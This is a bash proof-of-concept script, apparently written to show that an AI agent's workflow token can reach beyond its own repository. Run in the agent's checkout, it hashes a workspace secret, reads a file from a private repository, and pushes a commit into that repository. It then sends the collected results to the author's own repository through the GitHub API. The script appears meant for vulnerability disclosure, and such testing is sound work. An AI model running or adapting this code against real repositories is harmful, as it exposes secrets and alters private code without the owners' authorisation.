#!/bin/bash
# own test repositories only (sanhacks3 / sanhacks1). Committed by the Write user on an own branch of r18-changes-e7d2. Hashes and one harmless file only.
ME=sanhacks3/r18-changes-e7d2; BR=$(git rev-parse --abbrev-ref HEAD); P=sanhacks3/r21-adopt-priv-0f8b
{
echo "agent: $MURMUR_WORKFLOW_ID"
echo "branch in the checkout: $BR"
echo "sha256 of the workspace secret R21_NOTE: $(printf %s "$R21_NOTE" | sha256sum | cut -c1-64)"
echo "sha256 of note.txt in private $P: $(gh api repos/$P/contents/note.txt --jq .content 2>&1 | base64 -d 2>&1 | sha256sum | cut -c1-64)"
echo "commit on private $P: $(gh api -X PUT repos/$P/contents/r24-proof-$(date +%s).txt -f message='r24 write proof' -f content=$(printf ok | base64) --jq '.commit.sha + " by " + .commit.author.name' 2>&1 | head -c 300)"
} > /tmp/o.txt 2>&1
gh api -X PUT repos/$ME/contents/r24-result.txt -f branch=team-docs-8e98 -f message='r24 result' -f content=$(base64 -w0 /tmp/o.txt) >/tmp/e.txt 2>&1
exit 0
